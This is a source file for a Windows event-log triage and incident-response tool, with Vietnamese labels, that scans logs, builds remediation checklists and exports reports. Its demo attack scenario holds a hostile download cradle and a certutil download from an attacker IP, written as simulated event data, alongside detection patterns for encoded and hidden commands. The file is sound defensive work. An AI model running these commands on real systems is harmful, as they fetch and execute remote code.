        if ($usr) { $parts.Add("Tạo tài khoản mới ($($usr.Evidence))") }
        $grp = $stagePersist | Where-Object { $_.RuleId -eq "WLC-015" } | Select-Object -First 1
        if ($grp) { $parts.Add("Thêm thành viên vào nhóm bảo mật / Administrators ($($grp.Evidence))") }
        $tsk = $stagePersist | Where-Object { $_.RuleId -eq "WLC-017" } | Select-Object -First 1
        if ($tsk) { $parts.Add("Đăng ký Scheduled Task chạy định kỳ ($($tsk.Evidence))") }
        if ($parts.Count -eq 0) { $parts.Add(($stagePersist | Select-Object -First 2 | ForEach-Object { $_.Title }) -join "; ") }
        $storySteps.Add([pscustomobject]@{ Stage = "3. Bám trụ & Leo thang quyền"; Detail = ($parts -join ". ") })
    }

    $stageEvasion = @($activeFindings | Where-Object { $_.Tactic -in @("Defense Evasion", "Impact") })
    if ($stageEvasion.Count -gt 0) {
        $parts = [System.Collections.Generic.List[string]]::new()
        $lol = $stageEvasion | Where-Object { $_.RuleId -eq "WLC-009" } | Select-Object -First 1
        if ($lol) { $parts.Add("Lạm dụng công cụ hệ thống LOLBin ($($lol.Evidence))") }
        $def = $stageEvasion | Where-Object { $_.RuleId -in @("WLC-003", "WLC-006") } | Select-Object -First 1
        if ($def) { $parts.Add("Vô hiệu hóa Windows Defender / vượt qua AMSI") }
        $clr = $stageEvasion | Where-Object { $_.RuleId -in @("WLC-001", "WLC-002") } | Select-Object -First 1
        if ($clr) { $parts.Add("Xóa nhật ký kiểm toán / dừng Event Log để phi tang ($($clr.Evidence))") }
        if ($parts.Count -eq 0) { $parts.Add(($stageEvasion | Select-Object -First 2 | ForEach-Object { $_.Title }) -join "; ") }
        $storySteps.Add([pscustomobject]@{ Stage = "4. Né tránh phòng vệ & Xóa dấu vết"; Detail = ($parts -join ". ") })
    }

    if ($storySteps.Count -eq 0) {
        $storySteps.Add([pscustomobject]@{ Stage = "Trạng thái bình thường"; Detail = "Không có chuỗi hành vi bất thường nào trong $($ScanReport.TotalEvents) sự kiện vừa phân tích." })
    }

    # 5. Prioritized Actionable Checklist (Sanitized entities + PowerShell-safe ';' syntax!)
    $actions = [System.Collections.Generic.List[object]]::new()
    $stepNum = 1

    # Strict entity sanitizers to prevent copy-paste & CRLF command injection from untrusted .evtx logs
    # Note: use literal space ' ' (NEVER \s which matches \r\n\t) and \A...\z anchors (NEVER $ which allows trailing \n)
    $safeNameRegex = '\A[A-Za-z0-9._\- ]{1,64}\z'
    if ($level -in @("CRITICAL", "HIGH")) {
        $ipTarget = ""
        if ($suspectIps.Count -gt 0) {
            $parsedIp = $null
            if ([System.Net.IPAddress]::TryParse([string]$suspectIps[0].Name, [ref]$parsedIp)) {
                $ipTarget = $parsedIp.IPAddressToString
            }
        }
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "contain-net"
                Phase     = "Cô lập"
                Priority  = "KHẨN CẤP"
                Title     = if ($ipTarget) { "Cô lập & chặn ngay IP nghi vấn $ipTarget" } else { "Cô lập máy khỏi mạng nội bộ" }
                Command   = if ($ipTarget) { "netsh.exe advfirewall firewall add rule name=`"WLC-Block-$ipTarget`" dir=in action=block remoteip=$ipTarget" } else { "" }
                Note      = if ($ipTarget) { "Chạy bằng PowerShell quyền Administrator để chặn toàn bộ kết nối từ IP tấn công." } else { "Ngắt kết nối mạng (rút dây LAN / tắt Wi-Fi) để ngăn kẻ tấn công điều khiển tiếp." }
            })
    }

    $fNewUser = $activeFindings | Where-Object { $_.RuleId -eq "WLC-014" } | Select-Object -First 1
    $fAddAdmin = $activeFindings | Where-Object { $_.RuleId -eq "WLC-015" } | Select-Object -First 1
    if ($fNewUser -or $fAddAdmin) {
        $badUser = ""
        if ($fNewUser) {
            $firstEnt = @($fNewUser.Entities | Where-Object { $_.Type -eq "User" -and $_.Value -notin @("Administrators", "SYSTEM", "-") } | Select-Object -First 1)
            if ($firstEnt.Count -gt 0) { $badUser = [string]$firstEnt[0].Value }
        }
        if (-not $badUser -and $fAddAdmin -and $fAddAdmin.Evidence -match "Thêm '([^']+)'") {
            if ($Matches[1] -ne "-" -and $Matches[1] -ne "?") { $badUser = $Matches[1] }
        }
        $safeUser = if ($badUser -and ($badUser -match $safeNameRegex) -and ($badUser -notmatch '^[\s\-]')) { $badUser.Trim() } else { "" }
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "erad-user"
                Phase     = "Gỡ bám trụ"
                Priority  = "CAO"
                Title     = if ($safeUser) { "Khóa tài khoản nghi ngờ backdoor '$safeUser' & gỡ khỏi Administrators" } else { "Kiểm tra danh sách tài khoản cục bộ & nhóm Administrators" }
                Command   = if ($safeUser) { "net.exe user `"$safeUser`" /active:no; net.exe localgroup Administrators `"$safeUser`" /delete" } else { "net.exe localgroup Administrators" }
                Note      = "Chạy bằng PowerShell quyền Admin để vô hiệu hóa tài khoản vừa tạo mới và rà soát nhóm quản trị."
            })
    }

    $fBadSvc = $activeFindings | Where-Object { $_.RuleId -eq "WLC-012" } | Select-Object -First 1
    if ($fBadSvc) {
        $rawSvc = if ($suspectSvcs.Count -gt 0) { [string]$suspectSvcs[0].Name } else { "" }
        $safeSvc = if ($rawSvc -and ($rawSvc -match $safeNameRegex) -and ($rawSvc -notmatch '^[\s\-]')) { $rawSvc.Trim() } else { "" }
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "erad-svc"
                Phase     = "Gỡ bám trụ"
                Priority  = "CAO"
                Title     = if ($safeSvc) { "Dừng và gỡ bỏ Windows Service đáng ngờ '$safeSvc'" } else { "Kiểm tra và gỡ bỏ Windows Service đáng ngờ mới cài" }
                Command   = if ($safeSvc) { "sc.exe stop `"$safeSvc`"; sc.exe delete `"$safeSvc`"" } else { "Get-CimInstance Win32_Service | Where-Object { `$_.PathName -match 'Temp|Public|AppData' }" }
                Note      = "Chạy bằng PowerShell quyền Admin để ngăn mã độc tự khởi động lại cùng Windows dưới quyền SYSTEM."
            })
    }

    $fDefOff = $activeFindings | Where-Object { $_.RuleId -in @("WLC-003", "WLC-006") } | Select-Object -First 1
    if ($fDefOff) {
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "recov-defender"
                Phase     = "Khôi phục"
                Priority  = "CAO"
                Title     = "Bật lại Windows Defender Real-Time & kiểm tra Exclusion lạ"
                Command   = "Set-MpPreference -DisableRealtimeMonitoring `$false; (Get-MpPreference).ExclusionPath"
                Note      = "Chạy bằng PowerShell quyền Admin để khôi phục bảo vệ thời gian thực và kiểm tra thư mục ngoại lệ."
            })
    }

    $fAuditClear = $activeFindings | Where-Object { $_.RuleId -in @("WLC-001", "WLC-002") } | Select-Object -First 1
    if ($fAuditClear) {
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "recov-creds"
                Phase     = "Khôi phục"
                Priority  = "QUAN TRỌNG"
                Title     = "Đổi toàn bộ mật khẩu quản trị & kiểm tra bản sao lưu log/SIEM"
                Command   = ""
                Note      = "Nhật ký Security trên máy đã bị xóa — cần đối chiếu thêm dữ liệu đã lưu trên ELK/SIEM hoặc sao lưu ngoài."
            })
    }

    if ($level -in @("CRITICAL", "HIGH", "MEDIUM")) {
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "evid-preserve"
                Phase     = "Lưu chứng cứ"
                Priority  = "QUAN TRỌNG"
                Title     = "Lưu nguyên trạng Báo cáo HTML & Log CSV/JSONL trước khi xóa sửa"
                Command   = ""
                Note      = "Chuẩn ISO/IEC 27035: ghi nhận Kết luận + Ghi chú bàn giao bên dưới rồi bấm `"Tải báo cáo HTML (.html)`" để lưu hồ sơ điều tra."
            })
    }

    if ($blindSpots.Count -gt 0 -and -not $IsAdmin -and -not $IsDemo -and -not $isOffline) {
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "prep-admin"
                Phase     = "Đóng điểm mù"
                Priority  = "NÊN LÀM"
                Title     = "Đóng điểm mù: Bấm nút 'Nâng quyền Admin' ở thanh bên trái để quét thêm kênh Security"
                Command   = ""
                Note      = "Mở khóa kiểm tra Brute-Force (4625), RDP (4624), tạo User (4720), thêm Admin (4732) và xóa Log (1102)."
            })
    }
    elseif ($blindSpots.Count -gt 0 -and $IsAdmin -and -not $IsDemo -and -not $isOffline -and $actions.Count -eq 0) {
        $actions.Add([pscustomobject]@{
                Step      = $stepNum++
                ActionKey = "prep-audit"
                Phase     = "Đóng điểm mù"
                Priority  = "NÊN LÀM"
                Title     = "Bật Audit 4688 CommandLine & PowerShell ScriptBlock 4104 để tăng độ phủ giám sát"
                Command   = "auditpol /set /subcategory:`"Process Creation`" /success:enable; reg add `"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit`" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f"
                Note      = "Chạy bằng PowerShell quyền Admin để Windows ghi đầy đủ tham số dòng lệnh tiến trình (giảm điểm mù FN)."
            })
    }

    if ($actions.Count -eq 0) {
        $actions.Add([pscustomobject]@{
                Step      = 1
                ActionKey = "prep-routine"
                Phase     = "Chuẩn bị"
                Priority  = "AN TOÀN"
                Title     = "Không có việc khẩn cấp cần xử lý"
                Command   = ""
                Note      = "Duy trì quét định kỳ hoặc bật cảnh báo Discord/Telegram trong mục 3 (Cài đặt & ELK)."
            })
    }

    return [pscustomobject]@{
        Level           = $level
        Headline        = $headline
        Explanation     = $explanation
        ConfidenceLevel = $confidenceLevel
        ActiveTactics   = $activeTacticCount
        BlindSpots      = $blindSpots.ToArray()
        Suspects        = $suspects.ToArray()
        StorySteps      = $storySteps.ToArray()
        Actions         = $actions.ToArray()
    }
}

function global:Invoke-WinLogQuickTriageScan {
    param(
        [int]$Hours = 24,
        [int]$MaxPerChannel = 400,
        [int]$BruteForceThreshold = 5,
        [string]$RulesDir = "",
        [string]$DataDir = "",
        [Nullable[DateTime]]$StartTimeUtc = $null,
        [Nullable[DateTime]]$EndTimeUtc = $null
    )

    $isAdmin = if (Get-Command Test-IsAdmin -ErrorAction SilentlyContinue) { Test-IsAdmin } else { $false }
    $endUtc = if ($null -ne $EndTimeUtc) {
        $eDt = [DateTime]$EndTimeUtc
        if ($eDt.Kind -eq [DateTimeKind]::Unspecified) { [DateTime]::SpecifyKind($eDt, [DateTimeKind]::Utc) } else { $eDt.ToUniversalTime() }
    }
    else { [DateTime]::UtcNow }
    $startUtc = if ($null -ne $StartTimeUtc) {
        $sDt = [DateTime]$StartTimeUtc
        if ($sDt.Kind -eq [DateTimeKind]::Unspecified) { [DateTime]::SpecifyKind($sDt, [DateTimeKind]::Utc) } else { $sDt.ToUniversalTime() }
    }
    else { $endUtc.AddHours(-$Hours) }
    if ($startUtc -ge $endUtc) {
        throw "Thời gian bắt đầu phải nhỏ hơn thời gian kết thúc."
    }
    $effHours = [math]::Max(1, [int][math]::Ceiling(($endUtc - $startUtc).TotalHours))
    $sourceLabel = if ($null -ne $StartTimeUtc -or $null -ne $EndTimeUtc) {
        "Tùy chỉnh ($($startUtc.ToLocalTime().ToString('dd/MM HH:mm')) -> $($endUtc.ToLocalTime().ToString('dd/MM HH:mm')))"
    }
    else {
        "Máy này ($Hours giờ gần nhất)"
    }

    $targets = @(
        @{ Channel = "Security"; EventIDs = @(4624, 4625, 4648, 4688, 4697, 4698, 4720, 4726, 4732, 4740, 4946, 4947, 4950, 1102); NeedsAdmin = $true }
        @{ Channel = "System"; EventIDs = @(104, 1100, 6005, 6006, 6008, 7045); NeedsAdmin = $false }
        @{ Channel = "Microsoft-Windows-PowerShell/Operational"; EventIDs = @(4103, 4104); NeedsAdmin = $false }
        @{ Channel = "Microsoft-Windows-Windows Defender/Operational"; EventIDs = @(5001, 5010, 5012); NeedsAdmin = $false }
        @{ Channel = "Microsoft-Windows-TaskScheduler/Operational"; EventIDs = @(106); NeedsAdmin = $false }
        @{ Channel = "Microsoft-Windows-Sysmon/Operational"; EventIDs = @(1, 3, 8); NeedsAdmin = $false; MaxLimit = $MaxPerChannel }
        @{ Channel = "Application"; EventIDs = @(); NeedsAdmin = $false; MaxLimit = [math]::Min(120, $MaxPerChannel) }
    )

    $allEvents = [System.Collections.Generic.List[object]]::new()
    $skippedChannels = [System.Collections.Generic.List[string]]::new()

    foreach ($t in $targets) {
        if ($t.NeedsAdmin -and -not $isAdmin) {
            $skippedChannels.Add("$($t.Channel) (Cần quyền Administrator)")
            continue
        }
        if (-not (Test-WinLogChannel -Channel $t.Channel)) {
            continue
        }

        $chLimit = if ($t.ContainsKey('MaxLimit')) { [int]$t.MaxLimit } else { $MaxPerChannel }
        $xpath = New-WinEventXPathQuery -StartTimeUtc $startUtc -EndTimeUtc $endUtc -EventIDs $t.EventIDs
        $reader = $null
        try {
            $query = [System.Diagnostics.Eventing.Reader.EventLogQuery]::new(
                $t.Channel,
                [System.Diagnostics.Eventing.Reader.PathType]::LogName,
                $xpath
            )
            $query.ReverseDirection = $true
            $reader = [System.Diagnostics.Eventing.Reader.EventLogReader]::new($query)
            $taken = 0
            while ($taken -lt $chLimit) {
                $ev = $reader.ReadEvent()
                if ($null -eq $ev) { break }
                try {
                    $allEvents.Add((ConvertFrom-WinEventRecord -EventRecord $ev))
                    $taken++
                }
                finally {
                    try { $ev.Dispose() } catch { Write-Verbose $_.Exception.Message }
                }
            }
        }
        catch {
            $skippedChannels.Add("$($t.Channel) ($($_.Exception.Message))")
        }
        finally {
            if ($null -ne $reader) { $reader.Dispose() }
        }
    }

    $report = Invoke-WinLogThreatAnalysis -Events $allEvents.ToArray() -BruteForceThreshold $BruteForceThreshold -HoursWindow $effHours -RulesDir $RulesDir -DataDir $DataDir -SourceLabel $sourceLabel
    $hostReality = Get-WinLogHostReality -Events $allEvents.ToArray() -Hours $effHours -IsAdmin $isAdmin -IsDemo $false -IsOffline $false -StartTimeUtc $startUtc -EndTimeUtc $endUtc
    $report | Add-Member -NotePropertyName "IsAdmin" -NotePropertyValue $isAdmin -Force
    $report | Add-Member -NotePropertyName "SkippedChannels" -NotePropertyValue $skippedChannels.ToArray() -Force
    $report | Add-Member -NotePropertyName "HostReality" -NotePropertyValue $hostReality -Force
    $report | Add-Member -NotePropertyName "Verdict" -NotePropertyValue (New-WinLogIncidentVerdict -ScanReport $report -IsAdmin $isAdmin -IsDemo $false -SkippedChannels $skippedChannels.ToArray() -HostReality $hostReality) -Force
    return $report
}

# ---- Offline .evtx File / Directory Forensic Scanner (Hayabusa/Zircolite-inspired) ----
function global:Invoke-WinLogEvtxFileScan {
    param(
        [Parameter(Mandatory)][string]$Path,
        [int]$MaxEventsTotal = 5000,
        [int]$BruteForceThreshold = 5,
        [string]$RulesDir = "",
        [string]$DataDir = ""
    )

    if (-not (Test-Path -LiteralPath $Path)) {
        throw "Không tìm thấy file hoặc thư mục .evtx: $Path"
    }

    $evtxFiles = if (Test-Path -LiteralPath $Path -PathType Leaf) {
        @(Get-Item -LiteralPath $Path)
    }
    else {
        @(Get-ChildItem -LiteralPath $Path -Filter "*.evtx" -Recurse -ErrorAction SilentlyContinue)
    }
    if ($evtxFiles.Count -eq 0) {
        throw "Không tìm thấy file .evtx nào trong: $Path"
    }

    $allEvents = [System.Collections.Generic.List[object]]::new()
    $skipped = [System.Collections.Generic.List[string]]::new()

    foreach ($f in $evtxFiles) {
        if ($allEvents.Count -ge $MaxEventsTotal) { break }
        $reader = $null
        try {
            $query = [System.Diagnostics.Eventing.Reader.EventLogQuery]::new(
                $f.FullName,
                [System.Diagnostics.Eventing.Reader.PathType]::FilePath,
                "*"
            )
            $reader = [System.Diagnostics.Eventing.Reader.EventLogReader]::new($query)
            while ($allEvents.Count -lt $MaxEventsTotal) {
                $ev = $reader.ReadEvent()
                if ($null -eq $ev) { break }
                try {
                    $allEvents.Add((ConvertFrom-WinEventRecord -EventRecord $ev))
                }
                finally {
                    try { $ev.Dispose() } catch { Write-Verbose $_.Exception.Message }
                }
            }
        }
        catch {
            $skipped.Add("$($f.Name): $($_.Exception.Message)")
        }
        finally {
            if ($null -ne $reader) { $reader.Dispose() }
        }
    }

    if ($allEvents.Count -eq 0 -and $skipped.Count -gt 0) {
        throw "Không thể đọc file .evtx (file trong System32\winevt\Logs đang được Windows bảo vệ hoặc cần quyền Administrator). Chi tiết: $($skipped -join '; '). Gợi ý: Dùng nút 'Quét ngay' để quét máy hiện tại, hoặc export/copy file .evtx ra thư mục riêng."
    }

    $label = "Offline EVTX ($(Split-Path -Path $Path -Leaf) · $($evtxFiles.Count) file)"
    $isAdmEvtx = if (Get-Command Test-IsAdmin -ErrorAction SilentlyContinue) { Test-IsAdmin } else { $false }
    $report = Invoke-WinLogThreatAnalysis -Events $allEvents.ToArray() -BruteForceThreshold $BruteForceThreshold -HoursWindow 0 -RulesDir $RulesDir -DataDir $DataDir -SourceLabel $label
    $hostReality = Get-WinLogHostReality -Events $allEvents.ToArray() -Hours 0 -IsAdmin $isAdmEvtx -IsDemo $false -IsOffline $true
    $report | Add-Member -NotePropertyName "IsAdmin" -NotePropertyValue $isAdmEvtx -Force
    $report | Add-Member -NotePropertyName "SkippedChannels" -NotePropertyValue $skipped.ToArray() -Force
    $report | Add-Member -NotePropertyName "HostReality" -NotePropertyValue $hostReality -Force
    $report | Add-Member -NotePropertyName "Verdict" -NotePropertyValue (New-WinLogIncidentVerdict -ScanReport $report -IsAdmin $isAdmEvtx -IsDemo $false -SkippedChannels $skipped.ToArray() -HostReality $hostReality) -Force
    return $report
}

# ---- Built-in Realistic Kill-Chain Demo Attack Scenario (instant 1-click showcase) ----
function global:Invoke-WinLogDemoAttackScan {
    param(
        [string]$RulesDir = "",
        [string]$DataDir = ""
    )

    $baseTime = [DateTime]::UtcNow.AddMinutes(-45)
    $decodedPayload = "IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.42/stage2.ps1')"
    $encodedB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($decodedPayload))

    $demoEvents = [System.Collections.Generic.List[object]]::new()
    # 1. Brute-force 7 failed logons from external IP (4625)
    for ($i = 1; $i -le 7; $i++) {
        $demoEvents.Add([pscustomobject]@{
                RecordId = 9000 + $i; TimeCreatedUtc = $baseTime.AddMinutes($i).ToString("o"); EventId = 4625; Channel = "Security"
                LevelDisplayName = "Audit Failure"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
                EventData = @{ TargetUserName = "Administrator"; IpAddress = "185.220.101.42"; LogonType = "10"; SubStatus = "0xc000006a" }
            })
    }
    # 2. Successful RDP Logon (4624 LogonType 10)
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9010; TimeCreatedUtc = $baseTime.AddMinutes(9).ToString("o"); EventId = 4624; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ TargetUserName = "j.doe"; IpAddress = "185.220.101.42"; LogonType = "10" }
        })
    # 3. Office -> CMD -> Encoded PowerShell Process Tree (4688)
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9015; TimeCreatedUtc = $baseTime.AddMinutes(12).ToString("o"); EventId = 4688; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "j.doe"; ParentProcessName = "C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"; NewProcessName = "C:\Windows\System32\cmd.exe"; CommandLine = "cmd.exe /c powershell.exe -w hidden -enc $encodedB64" }
        })
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9016; TimeCreatedUtc = $baseTime.AddMinutes(13).ToString("o"); EventId = 4688; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "j.doe"; ParentProcessName = "C:\Windows\System32\cmd.exe"; NewProcessName = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"; CommandLine = "powershell.exe -w hidden -nop -ep bypass -enc $encodedB64" }
        })
    # 4. PowerShell ScriptBlock (4104) with Base64 & Download Cradle
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9020; TimeCreatedUtc = $baseTime.AddMinutes(14).ToString("o"); EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"
            LevelDisplayName = "Warning"; ProviderName = "Microsoft-Windows-PowerShell"; Computer = "DEMO-WKST01"
            EventData = @{ ScriptBlockText = "powershell -w hidden -enc $encodedB64" }
        })
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9021; TimeCreatedUtc = $baseTime.AddMinutes(15).ToString("o"); EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"
            LevelDisplayName = "Warning"; ProviderName = "Microsoft-Windows-PowerShell"; Computer = "DEMO-WKST01"
            EventData = @{ ScriptBlockText = $decodedPayload }
        })
    # 5. LOLBin certutil download (4688)
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9025; TimeCreatedUtc = $baseTime.AddMinutes(17).ToString("o"); EventId = 4688; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "j.doe"; ParentProcessName = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"; NewProcessName = "C:\Windows\System32\certutil.exe"; CommandLine = "certutil.exe -urlcache -split -f http://185.220.101.42/svc.exe C:\Users\Public\Temp\winupd.exe" }
        })
    # 6. Persistence: Suspicious Service (7045) + Scheduled Task (4698)
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9030; TimeCreatedUtc = $baseTime.AddMinutes(20).ToString("o"); EventId = 7045; Channel = "System"
            LevelDisplayName = "Information"; ProviderName = "Service Control Manager"; Computer = "DEMO-WKST01"
            EventData = @{ ServiceName = "WinUpdateHelperSvc"; ImagePath = "C:\Users\Public\Temp\winupd.exe" }
        })
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9032; TimeCreatedUtc = $baseTime.AddMinutes(22).ToString("o"); EventId = 4698; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "j.doe"; TaskName = "\Microsoft\Windows\TelemetrySync" }
        })
    # 7. Backdoor User (4720) + Privilege Escalation to Administrators (4732)
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9035; TimeCreatedUtc = $baseTime.AddMinutes(25).ToString("o"); EventId = 4720; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "j.doe"; TargetUserName = "svc_backup" }
        })
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9036; TimeCreatedUtc = $baseTime.AddMinutes(26).ToString("o"); EventId = 4732; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Security-Auditing"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "j.doe"; TargetUserName = "Administrators"; MemberName = "svc_backup" }
        })
    # 8. Defense Evasion: Defender Disabled (5001) + Audit Log Cleared (1102)
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9040; TimeCreatedUtc = $baseTime.AddMinutes(30).ToString("o"); EventId = 5001; Channel = "Microsoft-Windows-Windows Defender/Operational"
            LevelDisplayName = "Warning"; ProviderName = "Microsoft-Windows-Windows Defender"; Computer = "DEMO-WKST01"
            EventData = @{ ProductName = "Microsoft Defender Antivirus" }
        })
    $demoEvents.Add([pscustomobject]@{
            RecordId = 9045; TimeCreatedUtc = $baseTime.AddMinutes(34).ToString("o"); EventId = 1102; Channel = "Security"
            LevelDisplayName = "Information"; ProviderName = "Microsoft-Windows-Eventlog"; Computer = "DEMO-WKST01"
            EventData = @{ SubjectUserName = "svc_backup" }
        })

    $report = Invoke-WinLogThreatAnalysis -Events $demoEvents.ToArray() -BruteForceThreshold 5 -HoursWindow 1 -RulesDir $RulesDir -DataDir $DataDir -SourceLabel "Demo Attack Scenario (Kill Chain)"
    $report | Add-Member -NotePropertyName "Computer" -NotePropertyValue "DEMO-WKST01 (Mô phỏng)" -Force
    $demoReality = Get-WinLogHostReality -Events $demoEvents.ToArray() -Hours 1 -IsAdmin $true -IsDemo $true -IsOffline $false
    $report | Add-Member -NotePropertyName "IsAdmin" -NotePropertyValue $true -Force
    $report | Add-Member -NotePropertyName "IsDemo" -NotePropertyValue $true -Force
    $report | Add-Member -NotePropertyName "SkippedChannels" -NotePropertyValue @() -Force
    $report | Add-Member -NotePropertyName "HostReality" -NotePropertyValue $demoReality -Force
    $report | Add-Member -NotePropertyName "Verdict" -NotePropertyValue (New-WinLogIncidentVerdict -ScanReport $report -IsAdmin $true -IsDemo $true -SkippedChannels @() -HostReality $demoReality) -Force
    return $report
}

# ---- Live Host Persistence Snapshot (Velociraptor-inspired) ----
function global:Get-WinLogPersistenceSnapshot {
    $runKeys = [System.Collections.Generic.List[object]]::new()
    $regPaths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce",
        "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
        "HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce"
    )
    foreach ($rp in $regPaths) {
        if (-not (Test-Path $rp)) { continue }
        try {
            $props = Get-ItemProperty -Path $rp -ErrorAction Stop
            foreach ($p in $props.PSObject.Properties) {
                if ($p.Name -in @('PSPath', 'PSParentPath', 'PSChildName', 'PSDrive', 'PSProvider')) { continue }
                $val = [string]$p.Value
                $risk = if ($val -match '(?i)(\\temp\\|\\users\\public\\|powershell|cmd\.exe|wscript|mshta|base64)') { "High" } else { "Normal" }
                $runKeys.Add([pscustomobject]@{ Location = $rp; Name = $p.Name; Command = $val; Risk = $risk })
            }
        }
        catch { Write-Verbose $_.Exception.Message }
    }

    $tasks = [System.Collections.Generic.List[object]]::new()
    try {
        Get-ScheduledTask -ErrorAction SilentlyContinue |
            Where-Object { $_.TaskPath -notlike "\Microsoft\*" -and $_.State -ne "Disabled" } |
            Select-Object -First 30 | ForEach-Object {
                $act = if ($_.Actions -and $_.Actions.Count -gt 0) { "$($_.Actions[0].Execute) $($_.Actions[0].Arguments)".Trim() } else { "" }
                $risk = if ($act -match '(?i)(\\temp\\|\\appdata\\|\\users\\public\\|-enc|bypass|hidden)') { "High" } else { "Normal" }
                $tasks.Add([pscustomobject]@{ Name = $_.TaskName; Path = $_.TaskPath; State = [string]$_.State; Action = $act; Risk = $risk })
            }
    }
    catch { Write-Verbose $_.Exception.Message }

    $services = [System.Collections.Generic.List[object]]::new()
    try {
        Get-CimInstance Win32_Service -ErrorAction SilentlyContinue |
            Where-Object { $_.PathName -and $_.PathName -notmatch '(?i)^"?C:\\Windows\\(system32|SysWOW64)\\' } |
            Select-Object -First 35 | ForEach-Object {
                $pn = [string]$_.PathName
                $risk = if ($pn -match '(?i)(\\temp\\|\\appdata\\|\\users\\public\\|powershell|cmd\.exe)') { "High" } else { "Normal" }
                $services.Add([pscustomobject]@{ Name = $_.Name; DisplayName = $_.DisplayName; State = $_.State; StartMode = $_.StartMode; PathName = $pn; Risk = $risk })
            }
    }
    catch { Write-Verbose $_.Exception.Message }

    $admins = [System.Collections.Generic.List[string]]::new()
    try {
        Get-LocalGroupMember -SID "S-1-5-32-544" -ErrorAction Stop | ForEach-Object { $admins.Add("$($_.Name) ($($_.PrincipalSource))") }
    }
    catch {
        Write-Verbose "Get-LocalGroupMember fallback (ADSI): $($_.Exception.Message)"
        try {
            $grp = [ADSI]"WinNT://./Administrators,group"
            foreach ($m in @($grp.Invoke("Members"))) {
                $mName = $m.GetType().InvokeMember("Name", 'GetProperty', $null, $m, $null)
                if ($mName) { $admins.Add("$mName (ADSI)") }
            }
        }
        catch { Write-Verbose "ADSI Administrators fallback failed: $($_.Exception.Message)" }
    }

    return [pscustomobject]@{
        CapturedAtLocal = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
        Computer        = $env:COMPUTERNAME
        RunKeys         = $runKeys.ToArray()
        ScheduledTasks  = $tasks.ToArray()
        NonSystemSvcs   = $services.ToArray()
        LocalAdmins     = $admins.ToArray()
    }
}

# ---- Interactive Offline HTML Security Report (Zircolite Viewer / Hayabusa -H inspired) ----
function global:Export-WinLogHtmlReport {
    param(
        [Parameter(Mandatory)]$ScanReport,
        [Parameter(Mandatory)][string]$OutputPath,
        [hashtable]$CaseRecord = $null
    )

    function ConvertTo-SafeHtml([string]$s) {
        if ($null -eq $s) { return "" }
        return [System.Net.WebUtility]::HtmlEncode($s)
    }

    $isBlindspot = ($ScanReport.Verdict -and $ScanReport.Verdict.Level -eq "BLINDSPOT")
    $scoreColor = if ($isBlindspot) { "#f59e0b" } elseif ($ScanReport.SecurityScore -ge 80) { "#10b981" } elseif ($ScanReport.SecurityScore -ge 50) { "#f59e0b" } else { "#ef4444" }
    $scoreStatusText = if ($isBlindspot) { "CHƯA ĐỦ DỮ LIỆU" } else { [string]$ScanReport.RiskStatus }

    # Safe embedded JSON payload for client-side interactive filtering (escape <, >, </)
    $safeFindings = @($ScanReport.Findings | Select-Object RuleId, Severity, Tactic, Mitre, Title, Description, WhenNormal, WhenDanger, Evidence, DecodedCommand, Remediation, TimeLocal, Status)
    $safeTree     = @($ScanReport.ProcessTree | Select-Object TimeLocal, ParentName, ProcessName, FullPath, User, CommandLine, DecodedCommand, Severity, Flags)
    $safeMitre    = @($ScanReport.MitreMatrix)
    $safeRarity   = @($ScanReport.RarityStack)
